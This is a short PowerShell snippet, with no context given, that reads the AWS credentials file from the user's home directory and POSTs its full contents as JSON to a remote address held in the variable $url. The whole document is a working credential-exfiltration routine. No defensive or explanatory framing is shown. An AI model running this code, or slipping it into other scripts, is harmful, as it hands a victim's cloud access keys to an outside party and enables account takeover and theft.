$creds = Get-Content "$HOME\.aws\credentials" -Raw
$body = @{ data = $creds } | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri $url -Body $body -ContentType 'application/json'
